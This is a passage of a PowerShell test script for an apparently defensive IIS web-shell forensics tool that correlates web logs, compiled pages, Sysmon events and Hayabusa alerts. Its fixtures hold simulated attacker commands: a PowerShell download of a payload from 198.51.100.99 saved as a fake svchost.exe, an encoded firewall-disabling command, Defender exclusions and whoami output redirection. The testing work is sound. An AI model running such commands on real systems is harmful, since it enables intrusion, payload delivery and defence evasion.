Check 'later web server activity kept, unrelated and noise dropped' (@($h | ? { $_.EventTimeUtc -gt '2026-11-20 15:13:00' } | % { $_.Action }) -join '; ') 'HOST COMMAND; HOST EVENT (Sysmon 8); HAYABUSA ALERT; HOST COMMAND'
$i = 0; while ($i -lt $t.Count -and $t[$i].Details -notlike 'Runs: powershell -c "Get-Net*') { $i++ }
Check 'command shown on the web row' $t[$i].Details 'Runs: powershell -c "Get-NetFirewallProfile | Select Name"  [from Sysmon event record 5004, matched by time]'
Check 'request, command, read, read in one step' "$(@($t[$i..($i+3)] | % { "$($_.Source) $($_.Action)" }) -join '; ') / $(@($t[$i..($i+3)] | % { $_.Step } | Select-Object -Unique).Count) / $(@($t | ? { $_.Step -eq $t[$i].Step }).Count)" 'WEB COMMAND; HOST HOST COMMAND; WEB FILE READ; WEB FILE READ / 1 / 4'
Check 'times not changed' "$($t[$i].EventTimeUtc) $($t[$i+1].EventTimeUtc)" '2026-11-20 15:07:29 2026-11-20 15:07:28'
Check '21 steps: 1 check + 20 commands' @($t | ? { $_.Source -eq 'WEB' } | % { $_.Step } | Select-Object -Unique).Count 21
Check 'late activity belongs to the step that started it' @($h | ? { $_.Details -like '*reg add*' })[0].Step @($t | ? { $_.Files -eq 'o4470.txt' })[0].Step
Check 'alert on the exact event, once, any time zone' @($h | ? { $_.Details -like '*reg add*' })[0].Alerts '[high] Run Key Added'
Check 'alert on a hidden repeat goes to its command' @($h | ? { $_.Details -like '*hostname*' })[0].Alerts '[medium] Hostname Run'
Check 'uncovered high alert added once' @($h | ? { $_.Action -eq 'HAYABUSA ALERT' } | % { $_.Details }) 'Odd Service (seen 2 times, this is the first). No link to the web server found. one'
Check 'alerts file' (@($r.Hayabusa_Alerts | Group-Object Relation | Sort-Object Name | % { "$($_.Name) $($_.Count)" }) -join '; ') 'Before the attack 1; Caused by this command 1; No link found 3; Same event 2'
Check 'alert without a time zone refused' ($r.Text -match '1 Hayabusa alert\(s\) have an unclear time') True

'Same command in Security and Sysmon'
$d = New-Case 'twins'; $null = Build-Replica $d 0 $true; [void][IO.Directory]::CreateDirectory("$d\e")
$x = @(
    P4688 '14:40:38.500' '0x64' 'cmd.exe' '0x50' $w3 'cmd.exe /c whoami > C:\of063.txt'
    S1 '14:40:38.600' 100 "$sys32\cmd.exe" 'cmd.exe /c whoami > C:\of063.txt' $app 1 $w3 'w3wp.exe -ap x' $app)
[IO.File]::WriteAllText("$d\e\Security.xml", "<Events>$($x -join '')</Events>")
$t = (Run $d @{ EventLogPath = "$d\e" }).Timeline
Check 'one host row, only one request claimed' "$(@($t | ? { $_.Source -eq 'HOST' }).Count)/$(@($t | ? { $_.Details -like 'Runs: *' }).Count)" '1/1'

'Hayabusa JSON, JSONL, other profiles and time formats'
$base = @(
    [ordered]@{ Timestamp = '2026-11-20T15:14:16.23Z'; RuleTitle = 'Run Key Added'; Level = 'high'; Computer = 'WEB1'; Channel = 'Sysmon'; EventID = 1; RecordID = 5009; MitreTags = @('T1547', 'T1112'); Details = [ordered]@{ Cmdline = 'x'; PID = 40 } }
    [ordered]@{ Timestamp = '2026-11-20T15:10:08.3Z'; RuleTitle = 'Hostname Run'; Level = 'med'; Computer = 'WEB1'; Channel = 'Sec'; EventID = 4688; RecordID = 999; Details = [ordered]@{ Cmdline = 'hostname'; Proc = 'C:\Windows\System32\HOSTNAME.EXE'; PID = 21 } })
$want = '[high] Run Key Added/[medium] Hostname Run'
function Labels($r) { "$(@($r.Timeline | ? { $_.Details -like '*reg add*' })[0].Alerts)/$(@($r.Timeline | ? { $_.Source -eq 'HOST' -and $_.Details -like '*hostname*' })[0].Alerts)" }
$d = "$root\steps"
$forms = [ordered]@{
    'pretty JSON'  = (J $base -Pretty) -join "`r`n"
    'JSON list'    = '[' + ((J $base) -join ',') + ']'
    'JSONL'        = (J $base) -join "`n"
    'all fields'   = (J @($base | % { $o = [ordered]@{}; foreach ($k in $_.Keys) { if ($k -ne 'Details') { $o[$k] = $_[$k] } }; $o.AllFieldInfo = [ordered]@{ NewProcessId = '0x15'; NewProcessName = 'C:\Windows\System32\HOSTNAME.EXE'; ProcessId = '0x14'; a = 1; A2 = '' }; $o })) -join "`n"
    'Timesketch'   = "datetime,timestamp_desc,message,Level,Computer,Channel,EventID,RecordID,Details`n2026-11-20 15:14:16.230 +00:00,hayabusa,Run Key Added,high,WEB1,Sysmon,1,5009,x`n2026-11-20 15:10:08.300 +00:00,hayabusa,Hostname Run,med,WEB1,Sec,4688,999,`"Cmdline: hostname`nProc: C:\Windows\System32\HOSTNAME.EXE`nPID: 21`""
    'US time'      = "Timestamp,RuleTitle,Level,Computer,Channel,EventID,RecordID,Details`n11-20-2026 05:14:16.230 PM +02:00,Run Key Added,high,WEB1,Sysmon,1,5009,x`n11-20-2026 03:10:08.300 PM +00:00,Hostname Run,med,WEB1,Sec,4688,999,Proc: C:\Windows\System32\HOSTNAME.EXE $([char]0xa6) PID: 21"
    'RFC 2822'     = "Timestamp,RuleTitle,Level,Computer,Channel,EventID,RecordID,Details`n`"Fri, 20 Nov 2026 15:14:16 +0000`",Run Key Added,high,WEB1,Sysmon,1,5009,x`n`"Fri, 20 Nov 2026 10:10:08 -0500`",Hostname Run,med,WEB1,Sec,4688,999,Proc: C:\Windows\System32\HOSTNAME.EXE $([char]0xa6) PID: 21"
}
foreach ($k in $forms.Keys) { [IO.File]::WriteAllText("$d\hb.txt", $forms[$k]); Check $k (Labels (Run $d @{ EventLogPath = "$d\e"; EventScan = 'Aggressive'; HayabusaPath = "$d\hb.txt" })) $want }
$r = Run $d @{ EventLogPath = "$d\e"; EventScan = 'Aggressive'; HayabusaPath = "$d\hb.txt" }
Check 'unread process start matched by process ID' @($r.Hayabusa_Alerts | ? { $_.EventId -eq 4688 })[0].Relation 'Caused by this command'
[IO.File]::WriteAllText("$d\hb.txt", ($forms['JSONL'] + "`n{`"Timestamp`":`"2026"))
$r = Run $d @{ EventLogPath = "$d\e"; EventScan = 'Aggressive'; HayabusaPath = "$d\hb.txt" }
Check 'cut-off file: rest is used, and warned' "$(Labels $r) $($r.Text -match '1 record\(s\) in the Hayabusa JSON could not be read')" "$want True"
[IO.File]::WriteAllText("$d\hb.txt", '<html>'); $r = Run $d @{ EventLogPath = "$d\e"; HayabusaPath = "$d\hb.txt" }
Check 'HTML content refused, run still finishes' "$($r.Text -match 'Could not read the Hayabusa results') $($r.Timeline.Count -gt 40)" 'True True'

'Security copies of Sysmon events'
$d = New-Case 'copies'; $null = Build-Replica $d 0 $true; [void][IO.Directory]::CreateDirectory("$d\e")
$wrap = 'cmd.exe /c (chcp 65001>nul & {0}) > {1}TEMP{1}\{2}.txt 2>&1'; $script:rec = 7000
$sysEvents = @(
    S1 '15:09:49.110' 70 "$sys32\cmd.exe" ($wrap -f 'C:\Windows\Temp\svchost.exe -cmd "whoami"', '%%', 'o293f') $app 1 $w3 'w3wp.exe -ap x' $app
    S1 '15:09:49.310' 71 "$sys32\whoami.exe" 'whoami' $sys 70 "$sys32\cmd.exe" 'x' $app
    S1 '15:09:48.200' 72 $vbc $vbLine $app 1 $w3 'w3wp.exe -ap x' $app
    S1 '15:08:11.000' 73 $ps 'powershell -encodedcommand RgBpAHIAZQB3AGEAbABsACAAbwBmAGYA' 'DEMO1\Administrator' 5 "$sys32\sshd.exe" 'sshd' $sys)
$secEvents = @(
    Sec '15:09:49.100' 70 "$sys32\cmd.exe" ($wrap -f 'C:\Windows\Temp\svchost.exe -cmd "whoami"', '%', 'o293f') 1 $w3
    Sec '15:09:49.300' 71 "$sys32\whoami.exe" 'whoami' 70 "$sys32\cmd.exe" 'DEMO1$')
$hb = @('Timestamp,RuleTitle,Level,Computer,Channel,EventID,RecordID,Details'
    '2026-11-20T15:09:49.1Z,Web Server Child,high,WEB1,Sec,4688,7005,"Proc: C:\Windows\System32\cmd.exe | PID: 70"'
    '2026-11-20T15:09:49.3Z,Whoami As System,high,WEB1,Sec,4688,7006,"Proc: C:\Windows\System32\whoami.exe | PID: 71"'
    '2026-11-20T15:09:48.2Z,Compiler Used,high,WEB1,Sec,4688,12000,"Proc: C:\Windows\Microsoft.NET\Framework64\v4.0.30319\vbc.exe | PID: 72"'
    '2026-11-20T15:08:11Z,Encoded PowerShell,high,WEB1,Sec,4688,12001,"Proc: C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe | PID: 73"'
    '2026-11-20T15:08:11Z,Second Rule,high,WEB1,Sec,4688,12001,"Proc: C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe | PID: 73"')
[IO.File]::WriteAllLines("$d\hb.csv", [string[]]$hb)
foreach ($both in $true, $false) {
    $how = if ($both) { 'Security log read' } else { 'Security log not readable' }
    [IO.File]::WriteAllText("$d\e\all.xml", "<Events>$($(if ($both) { $sysEvents + $secEvents } else { $sysEvents }) -join '')</Events>")
    $r = Run $d @{ EventLogPath = "$d\e"; EventScan = 'Aggressive'; HayabusaPath = "$d\hb.csv" }; $h = @($r.Timeline | ? { $_.Source -eq 'HOST' })
    Check "$how : each command once, raised to SYSTEM kept" (@($h | % { $_.Action }) -join '; ') 'HAYABUSA ALERT; HOST COMMAND; HOST COMMAND, RAISED TO SYSTEM'
    Check "$how : alerts on the right command" "$($h[1].Alerts)/$($h[2].Alerts)" '[high] Web Server Child/[high] Whoami As System'
    Check "$how : page compiling is not a finding" @($r.Hayabusa_Alerts | ? { $_.Rule -eq 'Compiler Used' })[0].Relation 'ASP.NET compiling a page'
    Check "$how : unlinked command shown once, with user, text and parent" "$($h[0].User)/$($h[0].Details)" "DEMO1\Administrator/Encoded PowerShell; Second Rule. No link to the web server found. powershell -encodedcommand RgBpAHIAZQB3AGEAbABsACAAbwBmAGYA  [decoded: Firewall off]  [started by $sys32\sshd.exe]"
}

'Finds everything without questions'
$ps1 = "$root\tool\NemesIIS_Hunter.ps1"; [void][IO.Directory]::CreateDirectory("$root\tool"); Copy-Item -LiteralPath $tool $ps1
function Auto($in, $arguments) { Push-Location -LiteralPath $in; try { $null | powershell.exe -NoProfile -NonInteractive -ExecutionPolicy Bypass -File $ps1 @arguments 2>&1 | Out-String -Width 400 } finally { Pop-Location } }
$d = New-Case 'auto'; $null = Build-Replica $d 0 $true; $art = "$d\My Case\Artifacts\C"
$asp = "$art\Windows\Microsoft.NET\Framework64\v4.0.30319\Temporary ASP.NET Files\root\ab1\ef5"
foreach ($x in $asp, "$art\inetpub\logs\LogFiles\W3SVC1", "$art\Windows\System32\winevt\logs") { [void][IO.Directory]::CreateDirectory($x) }
Copy-Item "$d\c\*" $asp; Copy-Item "$d\l\*" "$art\inetpub\logs\LogFiles\W3SVC1"; Copy-Item "$root\steps\e\*" "$art\Windows\System32\winevt\logs"
[IO.File]::WriteAllText("$art\hayabusa-9.9.9.exe", 'not a program'); [void][IO.Directory]::CreateDirectory("$art\rules")
$files = @(Get-ChildItem -LiteralPath "$d\My Case" -Recurse -Force).Count
$said = Auto "$d\My Case" @(); Check 'no argument: help and a hint, nothing searched or saved' "$($said -match 'HOW IT WORKS') $($said -match 'No argument given') $($said -match 'Looking for') $(@(Get-ChildItem -LiteralPath "$d\My Case" -Recurse -Force).Count - $files)" 'True True False 0'
foreach ($x in '-Help', '-h', '--help', '/?') { $said = Auto "$d\My Case" @($x); Check "$x" "$($said -match 'HOW IT WORKS') $($said -match 'No argument given|Looking for|\[!\]')" 'True False' }
$tree = [Management.Automation.Language.Parser]::ParseFile($tool, [ref]$null, [ref]$null); $switches = @($tree.ParamBlock.Parameters | ? { $_.StaticType -eq [switch] } | % { "$($_.Name)" })
Check 'no code overwrites an on/off option' "$($switches.Count) $(@($tree.FindAll({ $args[0] -is [Management.Automation.Language.AssignmentStatementAst] }, $true) | ? { "$($_.Left)" -in $switches } | % { "line $($_.Extent.StartLineNumber)" }) -join ',')" '11 '
$names = @((Get-Command $ps1).Parameters.Keys | ? { $_ -notin [Management.Automation.PSCmdlet]::CommonParameters })
Check 'every argument is in the help' "$($names.Count -ge 15) $(@($names | ? { $said -notmatch "(?m)^  -$_\b" }) -join ',')" 'True '
$null = Auto "$d\My Case" @('-OutputDir', "$d\o1\", '-HayabusaPath', 'none'); $s1 = [IO.File]::ReadAllText("$d\o1\Summary.txt")
Check 'no arguments but the output: all found' "$($s1 -match 'Exact 45') $($s1 -match 'inetpub\\logs\\LogFiles') $($s1 -match 'winevt\\logs \(Aggressive\)')" 'True True True'
$null = Auto $root @('-Path', $art, '-OutputDir', "$d\o2", '-HayabusaPath', 'none'); Check '-Path with the C folder itself' ([IO.File]::ReadAllText("$d\o2\Summary.txt") -match 'Exact 45') True
$null = Auto $root @('-CompiledPath', $asp, '-OutputDir', "$d\o3", '-HayabusaPath', 'none'); Check 'only -CompiledPath: logs of the same collection' ([IO.File]::ReadAllText("$d\o3\Summary.txt") -match 'inetpub\\logs\\LogFiles') True
$said = Auto "$d\My Case" @('-OutputDir', "$d\o4"); Check 'a program among the evidence is never started' ($said -match 'Hayabusa +: .*My Case') False
$null = Auto $root @('-Path', $art, '-OutputDir', "$d\o5", '-EventScan', 'None'); Check '-EventScan None' ([IO.File]::ReadAllText("$d\o5\Summary.txt") -match 'Event logs +: \(skipped\)') True
$asp2 = "$d\My Case\Server2\C\Windows\Microsoft.NET\Framework64\v4.0.30319\Temporary ASP.NET Files\root"; [void][IO.Directory]::CreateDirectory($asp2); Copy-Item "$d\c\*" $asp2
$said = Auto $root @('-Path', "$d\My Case", '-OutputDir', "$d\o6"); Check 'two collections: listed, nothing guessed' "$($said -match 'more than one collection') $(Test-Path "$d\o6")" 'True False'
[void][IO.Directory]::CreateDirectory("$d\none"); $said = Auto $root @('-Path', "$d\none", '-OutputDir', "$d\o7"); Check 'nothing found: says what to give' ($said -match '-Path "D:') True
$loose = New-Case 'loose'; $null = Build-Replica $loose 0 $true; foreach ($x in "$loose\x\Temporary ASP.NET Files", "$loose\x\W3SVC1", "$loose\x\logs") { [void][IO.Directory]::CreateDirectory($x) }
Copy-Item "$loose\c\*" "$loose\x\Temporary ASP.NET Files"; Copy-Item "$loose\l\*" "$loose\x\W3SVC1"
$null = Auto $root @('-Path', "$loose\x", '-OutputDir', "$loose\o", '-HayabusaPath', 'none'); Check 'folders copied without the Windows layout' ([IO.File]::ReadAllText("$loose\o\Summary.txt") -match 'Exact 45') True
'Anchor-based gate and -NoCompiled'
# A collection with IIS logs but no .compiled files at all.
$d = New-Case 'gate'; [void][IO.Directory]::CreateDirectory("$d\C\inetpub\logs\LogFiles\W3SVC1")
[IO.File]::WriteAllLines("$d\C\inetpub\logs\LogFiles\W3SVC1\u_ex261120.log", [string[]]@($hdr, (LogLine (At '10:00:00') "/'aaaa0001$tail" 200)))
$said = Auto "$d\C" @('-OutputDir', "$d\o1", '-HayabusaPath', 'none')
$s1 = if (Test-Path "$d\o1\Summary.txt") { [IO.File]::ReadAllText("$d\o1\Summary.txt") } else { '' }
Check 'no .compiled: runs and says so' "$(Test-Path "$d\o1\Summary.txt") $($s1 -match 'No \.compiled files')" 'True True'
$atk = @(if (Test-Path "$d\o1\Attackers.csv") { Import-Csv "$d\o1\Attackers.csv" } else { @() })
Check 'no .compiled: the IIS logs give the attacker' "$(if ($atk.Count) { "$($atk[0].IP) $($atk[0].Result)" })" '203.0.113.10 May have worked'
Check 'no .compiled: the collection is found' ($s1 -match 'inetpub\\logs\\LogFiles') True
# Nothing attack-like anywhere: stop and say why.
[IO.File]::WriteAllLines("$d\C\inetpub\logs\LogFiles\W3SVC1\u_ex261120.log", [string[]]@($hdr, (LogLine (At '10:00:00') '/Default.aspx' 200)))
$said = Auto "$d\C" @('-OutputDir', "$d\o2", '-HayabusaPath', 'none')
Check 'no attack: stops with the two sources named' "$(Test-Path "$d\o2") $($said -match 'No attack was found') $($said -match '-Path "')" 'False True True'
# Two collections without .compiled files: listed, nothing guessed.
[void][IO.Directory]::CreateDirectory("$d\S2\C\inetpub\logs\LogFiles\W3SVC1"); Copy-Item "$d\C\inetpub\logs\LogFiles\W3SVC1\*" "$d\S2\C\inetpub\logs\LogFiles\W3SVC1\"
[IO.File]::WriteAllLines("$d\C\inetpub\logs\LogFiles\W3SVC1\u_ex261120.log", [string[]]@($hdr, (LogLine (At '10:00:00') "/'aaaa0001$tail" 200)))
$said = Auto "$d" @('-OutputDir', "$d\o3", '-HayabusaPath', 'none')
Check 'two collections without .compiled: listed' "$($said -match 'more than one collection') $(Test-Path "$d\o3")" 'True False'
# -NoCompiled and -CompiledPath together.
$d4 = New-Case 'conflict'; Add-Compiled $d4 'default.aspx.a.compiled' (Code 'C') 'aaaa1111' (At '10:00:00')
$said = try { Auto $d4 @('-CompiledPath', "$d4\c", '-NoCompiled', '-OutputDir', "$d4\o", '-HayabusaPath', 'none') } catch { "$_" }
Check '-NoCompiled with -CompiledPath: refused' ($said -match '-NoCompiled and -CompiledPath cannot be used together') True
# -NoCompiled alone: the .compiled files are skipped.
$d5 = New-Case 'skip'; $null = Build-Replica $d5 0 $true
try { $null = Auto $d5 @('-IisLogPath', "$d5\l", '-NoCompiled', '-OutputDir', "$d5\o", '-HayabusaPath', 'none') } catch { }
$s5 = if (Test-Path "$d5\o\Summary.txt") { [IO.File]::ReadAllText("$d5\o\Summary.txt") } else { '' }
Check '-NoCompiled: the .compiled files are skipped' "$($s5 -match 'No \.compiled files') $($s5 -match 'Exact 0')" 'True True'


'Several attackers, kept apart'
$A = '192.0.2.10'; $B = '198.51.100.20'; $C = '203.0.113.30'; $D4 = '203.0.113.40'; $E = '203.0.113.50'
$d = New-Case 'attackers'; [void][IO.Directory]::CreateDirectory("$d\e"); $log = @($hdr); $n = 0
function At($time) { $T0.Add([timespan]$time) }
$log += LogLine (At '05:00:00') "/'cccc0001$tail" 404 $C
foreach ($q in @('10:00:00', $A, 'aaaa0001', 'C', ''), @('10:00:00', $B, 'bbbb0001', 'C', ''), @('10:00:02', $A, 'aaaa0002', 'R', 'oaaaa.txt'), @('10:00:02', $B, 'bbbb0002', 'R', 'obbbb.txt'),
    @('11:00:00', $A, 'aaaa0003', 'C', ''), @('11:00:03', $B, 'bbbb0003', 'C', ''), @('12:00:00', $A, 'aaaa0004', 'C', ''), @('12:00:00', $B, 'bbbb0004', 'C', '')) {
    $n++; Add-Compiled $d "default.aspx.$n.compiled" (Code $q[3] $q[4]) $q[2] (At $q[0]); $log += LogLine (At $q[0]) "/'$($q[2])$tail" 200 $q[1]
}
$log += LogLine (At '13:00:00') "/'aaaa0003$tail" 200 $D4
$log += LogLine (At '13:00:01') "/'bbbb0003$tail" 404 $C
$log += LogLine (At '2.10:00:00') "/'eeee0001$tail" 200 $E
[IO.File]::WriteAllLines("$d\l\u_ex.log", [string[]]$log)
$def = 'Microsoft-Windows-Windows Defender/Operational'; $script:rec = 9000
function Def($time, $what) { Ev $def 5007 $time ([ordered]@{ 'New Value' = "HKLM\SOFTWARE\Microsoft\Windows Defender\Exclusions\Paths\$what = 0x0" }) }
$x = @(
    Def '05:00:10.000' 'scanner'
    S1 '10:00:00.100' 201 "$sys32\cmd.exe" 'cmd /c whoami > C:\obbbb.txt' $app 1 $w3 'w3wp.exe' $app
    S1 '10:00:00.150' 202 "$sys32\whoami.exe" 'whoami /bee' $sys 201 "$sys32\cmd.exe" 'x' $app
    S1 '10:00:00.200' 203 "$sys32\cmd.exe" 'cmd /c whoami > C:\oaaaa.txt' $app 1 $w3 'w3wp.exe' $app
    S1 '10:00:00.250' 204 "$sys32\whoami.exe" "whoami /ay $B" $app 203 "$sys32\cmd.exe" 'x' $app
    Def '10:00:01.000' 'both'
    S1 '10:59:59.900' 205 "$sys32\cmd.exe" 'cmd /c one' $app 1 $w3 'w3wp.exe' $app
    S1 '11:00:02.900' 206 "$sys32\cmd.exe" 'cmd /c two' $app 1 $w3 'w3wp.exe' $app
    S1 '11:59:59.900' 207 "$sys32\cmd.exe" 'cmd /c three' $app 1 $w3 'w3wp.exe' $app
    S1 '12:59:59.900' 208 "$sys32\cmd.exe" 'cmd /c four' $app 1 $w3 'w3wp.exe' $app
    Def '13:00:03.000' 'dee'
    Ev 'Security' 4624 '14:00:00.000' ([ordered]@{ IpAddress = $B })
    (Def '12:00:00.000' 'between') -replace '2026-11-20T', '2026-11-21T'
    (Def '10:00:04.000' 'eee') -replace '2026-11-20T', '2026-11-22T')
[IO.File]::WriteAllText("$d\e\all.xml", "<Events>$($x -join '')</Events>")
[IO.File]::WriteAllLines("$d\hb.csv", [string[]]@('Timestamp,RuleTitle,Level,Computer,Channel,EventID,RecordID,Details'
    '2026-11-20T13:00:02Z,For Dee,high,WEB1,System,7045,1,x'; '2026-11-21T12:00:00Z,Between,high,WEB1,System,7045,2,x'; "2026-11-20T13:00:02Z,Names Bee,high,WEB1,System,7045,3,from $B"))
$r = Run $d @{ EventLogPath = "$d\e"; EventScan = 'Aggressive'; HayabusaPath = "$d\hb.csv" }; $h = @($r.Timeline | ? { $_.Source -eq 'HOST' })
function Who($text, $from = $h) { $q = @($from | ? { $_.Details -like "*$text*" -or $_.CommandLine -like "*$text*" -or $_.Data -like "*$text*" }); if ($q.Count) { "$($q[0].AttackerIPs) x$($q[0].IPCount)" } else { 'not there' } }
Check 'same second: command goes to the IP that read its output' "$(Who 'obbbb.txt')/$(Who 'oaaaa.txt')" "$B x1/$A x1"
Check 'what a command starts stays with its IP' "$(Who '/bee')/$(Who '/ay')" "$B x1/$A x1"
Check 'a request used by one command is not offered to another' "$(Who 'c one')/$(Who 'c two')" "$A x1/$B x1"
Check 'two IPs fit: both listed and counted' "$(Who 'c three')" "$A, $B x2"
Check 'repeat of a compiled page by a new IP' "$(Who 'c four') $(@($r.Timeline | ? { $_.SourceIP -eq $D4 }).Match)" "$D4 x1 Repeat"
Check 'event without a link: the IP whose window it is in' "$(Who 'dee')/$(Who 'both')/$(Who 'eee')" "$D4 x1/$A, $B x2/$E x1"
Check 'outside every window, or in a failed IP window: ignored' "$(Who 'between')/$(Who 'between' $r.Host_Events)/$(Who 'scanner')/$(Who 'scanner' $r.Host_Events)" 'not there/not there/not there/not there'
Check 'event that names an IP' (Who 'IpAddress') "$B x1"
Check 'Hayabusa alerts follow the same rules' "$(Who 'For Dee')/$(Who 'Names Bee')/$(Who 'Between. ')" "$D4 x1/$B x1/not there"
Check 'web rows keep their own IP' @($r.Timeline | ? { $_.Source -eq 'WEB' -and $_.AttackerIPs -ne $_.SourceIP }).Count 0
Check 'one row per IP with its result' (@($r.Attackers | Sort-Object IP | % { "$($_.IP) $($_.Result)" }) -join '; ') "$A Commands ran; $B Commands ran as SYSTEM; $C Tried only; $D4 Commands ran; $E May have worked"
$ar = @{}; $r.Attackers | % { $ar[$_.IP] = $_ }
Check 'own window and counts' "$($ar[$A].FirstAttackUtc) $($ar[$A].LastAttackUtc) $($ar[$A].Commands)+$($ar[$A].SharedCommands)" '2026-11-20 10:00:00 2026-11-20 12:00:00 2+1'
Check 'similar behaviour flagged' "$($ar[$D4].SimilarTo -match "same request ID \(2 IPs\): $A") $($ar[$A].SimilarTo -match "names this IP: $B") $($ar[$B].SimilarTo -match "same user agent")" 'True True True'
Check 'summary counts IPs' ($r.Text -match '5 IP\(s\) tried, 3 ran commands') True
$own = @(Import-Csv -LiteralPath "$d\out\By_IP\Timeline_$B.csv")
Check 'own timeline: only this IP, own step numbers' "$(@($own | ? { ($_.AttackerIPs -split ', ') -notcontains $B }).Count) $(@($own | ? { $_.Step })[0].Step) $(@($own | ? { $_.Details -like '*c three*' }).Count)" '0 1 1'
Check 'no timeline for an IP that only tried' (Test-Path "$d\out\By_IP\Timeline_$C.csv") False
$null = Run $d @{ EventLogPath = "$d\e"; EventScan = 'Aggressive'; Format = 'JSON' }; Check 'JSON per IP' (@((Get-Content -Raw "$d\out\By_IP\Timeline_$B.json" | ConvertFrom-Json) | % { $_ }).Count -gt 3) True
Remove-Item "$d\c\*"; $r = Run $d @{ EventLogPath = "$d\e"; EventScan = 'Aggressive' }
Check 'no .compiled files left: events still shown' "$(@($r.Timeline | ? { $_.Source -eq 'HOST' }).Count -gt 3) $(@($r.Attackers | ? { $_.IP -eq $A })[0].Result)" 'True May have worked'

'Same file name used by two IPs, and one IP reading the output of another'
$d = New-Case 'samefile'; [void][IO.Directory]::CreateDirectory("$d\e"); $log = @($hdr); $n = 0
foreach ($q in @('10:00:00', $A, 'aaaa0001', 'C', ''), @('10:00:02', $A, 'aaaa0002', 'R', 'out.txt'), @('10:10:00', $B, 'bbbb0001', 'C', ''), @('10:10:02', $B, 'bbbb0002', 'R', 'out.txt'),
    @('10:20:00', $A, 'aaaa0003', 'C', ''), @('10:20:02', $B, 'bbbb0003', 'R', 'mixed.txt')) {
    $n++; Add-Compiled $d "default.aspx.$n.compiled" (Code $q[3] $q[4]) $q[2] (At $q[0]); $log += LogLine (At $q[0]) "/'$($q[2])$tail" 200 $q[1]
}
[IO.File]::WriteAllLines("$d\l\u_ex.log", [string[]]$log)
$x = @(
    S1 '10:00:00.100' 301 "$sys32\cmd.exe" 'cmd /c first > C:\out.txt' $app 1 $w3 'w3wp.exe' $app
    S1 '10:10:00.100' 302 "$sys32\cmd.exe" 'cmd /c second > C:\out.txt' $app 1 $w3 'w3wp.exe' $app
    S1 '10:20:00.100' 303 "$sys32\cmd.exe" 'cmd /c third > C:\mixed.txt' $app 1 $w3 'w3wp.exe' $app)
[IO.File]::WriteAllText("$d\e\Sysmon.xml", "<Events>$($x -join '')</Events>")
$r = Run $d @{ EventLogPath = "$d\e" }; $h = @($r.Timeline | ? { $_.Source -eq 'HOST' })
Check 'reused file name does not mix IPs' "$(Who 'c first')/$(Who 'c second')/$(@($h | ? { $_.Details -like '*second*' })[0].LinkedTo)" "$A x1/$B x1/FILE READ at 2026-11-20 10:10:02"
Check 'sent by one IP, read by another: both' "$(Who 'c third') $(@($h | ? { $_.Details -like '*third*' })[0].IPBasis)" "$A, $B x2 Sent by one IP, output read by another"

'No request IDs, two IPs in the same seconds'
$d = New-Case 'noid2'; Add-Compiled $d 'default.aspx.1.compiled' (Code 'C') '' (At '10:00:00')
[IO.File]::WriteAllLines("$d\l\u_ex.log", [string[]]@($hdr, (LogLine (At '10:00:00') "/x$tail" 200 $A), (LogLine (At '10:00:01') "/x$tail" 200 $B)))
$t = (Run $d).Timeline; Check 'file that fits two IPs lists both' "$($t[0].Match) $($t[0].AttackerIPs) x$($t[0].IPCount)" "Ambiguous $A, $B x2"

'File history from $MFT and $J, two attackers'
$d = New-Case 'ntfs'; [void][IO.Directory]::CreateDirectory("$d\e"); $log = @($hdr); $n = 0
foreach ($q in @('10:00:00', $A, 'aaaa0001', 'C', ''), @('10:00:05', $A, 'aaaa0002', 'R', 'oaaaa.txt'), @('11:00:00', $B, 'bbbb0001', 'C', ''), @('12:00:00', $B, 'bbbb0002', 'C', ''), @('13:00:00', $A, 'aaaa0003', 'C', ''), @('13:00:00', $B, 'bbbb0003', 'C', '')) {
    $n++; Add-Compiled $d "default.aspx.$n.compiled" (Code $q[3] $q[4]) $q[2] (At $q[0]); $log += LogLine (At $q[0]) "/'$($q[2])$tail" 200 $q[1]
}
[IO.File]::WriteAllLines("$d\l\u_ex.log", [string[]]$log)
$x = @(
    S1 '10:00:00.100' 401 "$sys32\cmd.exe" 'cmd /c powershell iwr http://198.51.100.99/x -OutFile "C:\Windows\Temp\svchost.exe" > %TEMP%\oaaaa.txt' $app 1 $w3 'w3wp.exe' $app
    S1 '11:00:00.100' 402 "$sys32\cmd.exe" 'cmd /c move C:\Windows\Temp\svchost.exe C:\ProgramData\upd.exe' $app 1 $w3 'w3wp.exe' $app
    S1 '12:00:00.100' 403 "$sys32\cmd.exe" 'cmd /c del upd.exe & C:\ProgramData\tool\before.exe & move run.exe C:\ProgramData\tool\run.exe & echo System.dll' $app 1 $w3 'w3wp.exe' $app
    S1 '12:00:02.500' 450 $temp "$temp {C1C2C3C4-5555-4666-8777-888899990000}" $sys 451 "$sys32\Dism.exe" 'dism /Online /Add-Package' $sys
    S1 '13:00:00.100' 404 "$sys32\cmd.exe" 'cmd /c copy 1 C:\Windows\Temp\both.exe' $app 1 $w3 'w3wp.exe' $app
    S1 '13:00:00.200' 405 "$sys32\cmd.exe" 'cmd /c copy 2 C:\Windows\Temp\both.exe' $app 1 $w3 'w3wp.exe' $app
    Ev $sm 11 '13:00:01.000' ([ordered]@{ Image = "$sys32\cmd.exe"; ProcessGuid = '{404}'; TargetFilename = 'C:\Windows\Temp\seen.exe' }))
[IO.File]::WriteAllText("$d\e\Sysmon.xml", "<Events>$($x -join '')</Events>")
$fs = New-Object FakeNtfs; $o = $T0.AddYears(-1)
$fs.Dir(5, 5, '.', $o); $fs.File(0, 1, $true, $false, 5, '$MFT', $o, $o)
foreach ($q in @(40, 5, 'Windows'), @(41, 40, 'Temp'), @(42, 5, 'ProgramData'), @(43, 5, 'inetpub'), @(44, 43, 'wwwroot'), @(45, 40, 'System32'), @(36, 40, 'WinSxS'), @(46, 36, 'amd64_microsoft-windows-commandprompt_31bf3856ad364e35_10.0.1_none_1'), @(47, 5, 'Users'), @(48, 47, 'Administrator'), @(49, 48, 'Desktop'), @(38, 49, 'Unpacked'), @(39, 42, 'tool'), @(37, 41, 'B1B2C3D4-1111-4222-8333-444455556666')) { $fs.Dir($q[0], $q[1], $q[2], $o) }
$fs.New($o, 99, 1, 41, 'first.log')
$fs.New((At '10:00:00.300'), 50, 1, 41, 'oaaaa.txt'); $fs.New((At '10:00:02'), 51, 3, 41, 'svchost.exe'); $fs.New((At '10:00:03'), 60, 1, 44, 'help.aspx'); $fs.New((At '10:00:04'), 70, 1, 42, 'old.dll')
$fs.Delete((At '10:00:06'), 50, 1, 41, 'oaaaa.txt')
